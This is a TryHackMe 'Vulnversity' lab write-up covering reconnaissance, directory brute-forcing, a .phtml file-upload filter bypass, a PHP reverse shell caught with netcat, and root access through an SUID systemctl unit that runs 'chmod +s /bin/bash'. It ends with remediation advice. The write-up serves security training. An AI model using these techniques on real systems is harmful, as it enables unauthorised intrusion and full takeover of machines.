# TryHackMe: Vulnversity

| Field | Details |
|---|---|
| **Platform** | [TryHackMe](https://tryhackme.com/room/vulnversity) |
| **Author** | obskurus ([tryhackme.com/p/obskurus](https://tryhackme.com/p/obskurus)) |
| **Difficulty** | Easy |
| **OS** | Linux (Ubuntu) |
| **Topics** | Active Reconnaissance, Directory Brute-Forcing, File Upload Bypass, SUID Privilege Escalation |
| **Tools** | `nmap`, `gobuster`, `Burp Suite`, `netcat`, `python3` |

---

## Table of Contents
1. [Reconnaissance](#1-reconnaissance)
2. [Web Directory Enumeration](#2-web-directory-enumeration)
3. [Exploitation: File Upload Filter Bypass](#3-exploitation-file-upload-filter-bypass)
4. [Privilege Escalation: SUID `systemctl`](#4-privilege-escalation-suid-systemctl)
5. [Remediation & Defensive Notes](#5-remediation--defensive-notes)

---

## 1. Reconnaissance

Start by enumerating open TCP ports and service versions using `nmap`:

```bash
nmap -sC -sV -T4 -oN vulnversity.nmap <TARGET_IP>
```

### Discovered Services

| Port | State | Service | Version / Notes |
|---|---|---|---|
| `21/tcp` | Open | FTP | `vsftpd 3.0.3` |
| `22/tcp` | Open | SSH | `OpenSSH 7.2p2` (Ubuntu Linux) |
| `139/tcp` | Open | NetBIOS-SSN | Samba `smbd 3.X - 4.X` |
| `445/tcp` | Open | Microsoft-DS | Samba `smbd 4.3.11-Ubuntu` |
| `3128/tcp` | Open | HTTP Proxy | `Squid http proxy 3.5.12` |
| `3333/tcp` | Open | HTTP | `Apache httpd 2.4.18` (Ubuntu) |

Port `3333` hosts an Apache web server running an educational university portal, making it the primary attack surface.

---

## 2. Web Directory Enumeration

Browse to `http://<TARGET_IP>:3333` and enumerate hidden paths with `gobuster`:

```bash
gobuster dir -u http://<TARGET_IP>:3333 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 40
```

Notable discovered endpoints:
- `/images/` (`301`)
- `/css/` (`301`)
- `/js/` (`301`)
- `/fonts/` (`301`)
- **`/internal/` (`301`)**

Navigating to `http://<TARGET_IP>:3333/internal/` reveals an unauthenticated file upload form.

---

## 3. Exploitation: File Upload Filter Bypass

Uploading a standard `.php` file is rejected by the application (`Extension not allowed`), indicating an extension check. Rather than an allowlist, applications often rely on incomplete blacklists.

### Step 1: Fuzzing Allowed Extensions in Burp Suite
1. Upload a dummy file and intercept the `POST /internal/index.php` request in **Burp Suite**.
2. Send the request to **Intruder** and mark the extension as the payload position: `filename="shell.§php§"`.
3. Test common PHP-interpreted extensions:
   - `.php` (Blocked)
   - `.php3` (Blocked)
   - `.php4` (Blocked)
   - `.php5` (Blocked)
   - **`.phtml` (Allowed — returns `"Success"` with a distinct response length)**

### Step 2: Catching a Reverse Shell
1. Prepare a PHP reverse shell (such as the PentestMonkey PHP reverse shell), set `$ip` to your TryHackMe VPN (`tun0`) IP and `$port` to `4444`, and save it as `shell.phtml`.
2. Start a Netcat listener locally:

```bash
nc -lvnp 4444
```

3. Upload `shell.phtml` via `/internal/`, then trigger execution by requesting the uploaded file:

```bash
curl http://<TARGET_IP>:3333/internal/uploads/shell.phtml
```

4. On the listener, a shell spawns as `www-data`. Upgrade to an interactive PTY shell:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
```

5. Check `/home` to identify the local user (`bill`) and retrieve the user flag:

```bash
ls -la /home
cat /home/bill/user.txt
```

```text
[Redacted: user flag in /home/bill/user.txt]
```

---

## 4. Privilege Escalation: SUID `systemctl`

Enumerate binaries with the **SUID** bit set (`4000`) owned by `root`:

```bash
find / -user root -perm -4000 -print 2>/dev/null
```

Among standard system utilities (`sudo`, `passwd`, `su`, `mount`), **`/bin/systemctl`** stands out as non-standard. Because `systemctl` runs with root privileges when SUID is set, a low-privileged user can link and start a custom `systemd` unit file to execute arbitrary commands as `root`.

### Creating & Executing a Malicious Unit File
1. Create a temporary `.service` unit that grants SUID permissions to `/bin/bash` (making privilege verification clean and reliable):

```bash
TF=$(mktemp).service
echo '[Service]
Type=oneshot
ExecStart=/bin/sh -c "chmod +s /bin/bash"

[Install]
WantedBy=multi-user.target' > $TF
```

2. Link, enable, and immediately start the service using `/bin/systemctl`:

```bash
/bin/systemctl link $TF
/bin/systemctl enable --now $TF
```

3. Spawn a privileged bash shell with `-p` (preserving effective UID):

```bash
/bin/bash -p
id
# uid=33(www-data) gid=33(www-data) euid=0(root) egid=0(root) groups=33(www-data)
```

4. Read the root flag:

```bash
cat /root/root.txt
```

```text
[Redacted: root flag in /root/root.txt]
```

---

## 5. Remediation & Defensive Notes

* **Replace Blacklists with Strict Allowlists:** Checking only against `.php` leaves alternative handlers (`.phtml`, `.phar`) exposed. Enforce an explicit allowlist of safe file types (e.g., `.png`, `.jpg`) and verify magic bytes server-side.
* **Isolate Uploaded Content:** Rename uploaded files to random UUIDs, store them outside the web root (or on dedicated object storage), and disable PHP/CGI execution in upload directories (`php_flag engine off` or handler restrictions).
* **Audit SUID/SGID Binaries:** Periodically check for dangerous SUID permissions (`find / -perm /6000 2>/dev/null`). Service managers like `systemctl` should never carry the SUID bit; delegate specific service restarts via tightly scoped `sudoers` rules instead.
